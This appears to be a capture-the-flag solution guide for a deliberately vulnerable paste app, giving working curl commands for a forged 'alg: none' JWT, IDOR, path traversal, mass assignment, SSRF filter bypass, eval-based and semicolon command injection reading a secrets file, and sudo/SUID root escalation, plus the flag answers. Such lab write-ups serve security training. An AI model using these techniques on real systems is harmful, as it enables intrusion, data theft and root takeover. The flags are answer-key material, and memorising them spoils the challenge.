# SpiderBin Enterprise v2.4.1 - Solution Guide

This CTF challenge contains a chain of vulnerabilities from JWT bypass to Root Privilege Escalation, including several alternative paths.

---

## Step 1: Flag 1 (JWT Secret & Private Paste)

### Primary Path: JWT "alg: none" Bypass & IDOR
1. Create a JWT header: `{"alg": "none"}` -> `eyJhbGciOiJub25lIn0`
2. Create a JWT payload: `{"id":1,"username":"admin","role":"admin"}` -> `eyJpZCI6MSwidXNlcm5hbWUiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9`
3. Concatenate with a dot: `eyJhbGciOiJub25lIn0.eyJpZCI6MSwidXNlcm5hbWUiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.`
4. List all pastes: `curl -H "Authorization: Bearer <forged_token>" http://localhost:5000/api/pastes`
5. Read the admin's private paste (IDOR).
**Flag 1:** `SPDSK-{idor_private_paste_read_001}`

### Alternative Path: Info Leak + Path Traversal
1. Request debug config: `curl -H "X-Spider-Debug: 1" http://localhost:5000/api/debug/config`. This reveals the JWT secret and internal notes.
2. Login as `reader`. Read the SQLite database directly from the backend data directory:
   `curl -H "Authorization: Bearer <token>" http://localhost:5000/api/files/download?filename=database.sqlite`
3. Download the DB and extract Flag 1 or browse for other secrets.

---

## Step 2: Flag 2 (Mass Assignment)
1. Login as `reader` / `Welcome1`.
2. Escalate to admin by injecting the `role` field:
   `curl -X POST http://localhost:5000/api/users/profile -H "Authorization: Bearer <token>" -H "Content-Type: application/json" -d '{"role":"admin"}'`
**Flag 2:** `SPDSK-{mass_assign_admin_escalation}`

---

## Step 3: Flag 3 (SSRF via Parameter Pollution)
1. Use the admin token.
2. Bypassing the `127.0.0.1` filter by sending an array:
   `curl -H "Authorization: Bearer <token>" "http://localhost:5000/api/admin/import?url=http://google.com&url=http://127.0.0.1/internal/health"`
**Flag 3:** `SPDSK-{ssrf_internal_bypass_441}`

---

## Step 4: Flag 4 (Node.js RCE)

### Primary Path: Insecure eval()
1. Encode payload: `require('child_process').execSync('cat /tmp/.app_secrets').toString()` to base64.
2. Send to `/api/admin/render`:
   `curl -X POST http://localhost:5000/api/admin/render -H "Authorization: Bearer <token>" -H "Content-Type: application/json" -d '{"theme":"<base64>"}'`

### Alternative Path: Command Injection
1. Use the paste stats endpoint with a semicolon:
   `curl -H "Authorization: Bearer <token>" "http://localhost:5000/api/pastes/<any_id>/stats?format=;cat%20/tmp/.app_secrets"`
**Flag 4:** `SPDSK-{node_rce_shell_achieved}`

---

## Step 5: Flag 5 (Root Privilege Escalation)

### Primary Path: Sudo Backup Bypass
1. Use RCE to pre-create a writable destination: `touch /tmp/flag && chmod 777 /tmp/flag`
2. Copy the root-only binary over it with sudo: `sudo /usr/local/bin/spiderbin-backup /root/golden_flag /tmp/flag`
3. Execute with secret: `/tmp/flag sp1d3r_0m3ga`

### Alternative Path: SUID Find
1. Locate the SUID binary: `find / -perm -4000 2>/dev/null` -> finds `/usr/local/bin/spider-find`.
2. Execute root command: `/usr/local/bin/spider-find . -exec /root/golden_flag sp1d3r_0m3ga \;`
**Flag 5:** `SPDSK-{root_privesc_golden_flag}`
